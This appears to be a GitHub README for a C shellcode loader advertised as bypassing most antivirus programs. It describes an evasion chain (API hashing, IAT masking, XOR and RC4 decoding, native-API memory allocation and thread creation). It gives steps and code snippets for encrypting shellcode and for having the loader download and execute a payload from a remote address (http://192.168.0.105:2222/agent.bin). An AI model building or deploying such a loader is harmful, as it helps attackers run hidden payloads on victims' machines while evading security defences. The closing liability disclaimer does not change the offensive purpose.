# pLoader-BypassAV
loader written in C bypasses most antivirus programs.

https://github.com/user-attachments/assets/718b330c-95d3-4323-9f75-6fbcee952c27
```
API Hash -> IAT Mask -> XOR Decode -> HTTP GET -> RC4 -> NtAlloc(RW) -> Copy -> NtProtect(RX) -> NtCreateThread -> NtWait
```
A detailed description is provided below 

### Encrypt shellcode
`RC4 Encrypt\main.c`
```
unsigned char key[] = "Sup333RStr0ngK333y"; <--- replace key

PS Z:\maldev\RC4 Ecrypt> .\encode.exe .\calc.bin .\calc_enc.bin
[+] Read 276 bytes from .\calc.bin
[+] Wrote 276 bytes to .\calc_enc.bin
```
### Replace the shellcode bytes in this section of the code
`pLoader.c`
```
    pBytes = (PBYTE)LocalAlloc(LPTR, 276); // <- your shellcode bytes 
    if (pBytes == NULL) {
        bSTATE = FALSE; goto _EndOfFunction;
    }

    while (sSize < 276) {    // <- your shellcode bytes 
        DWORD dwChunk = 0;
        BOOL ok = InternetReadFile(
            hInternetFile,
            pBytes + sSize,
            (DWORD)(276 - sSize),  // <- your shellcode bytes 
            &dwChunk);
```


### XOR Obfuscation
`obfuscator.py`
```
url = "http://192.168.0.105:2222/agent.bin"
key = b"Sup333RStr0ngK333y"
```
The author is not liable for any consequences or direct or indirect damages resulting from the use or misuse of the code. The user bears full responsibility for complying with applicable laws.
### Reference
https://www.ired.team/offensive-security/defense-evasion/windows-api-hashing-in-malware

https://github.com/manesec/shellcodeloader4mane

https://github.com/Maldev-Academy/ApiHashing

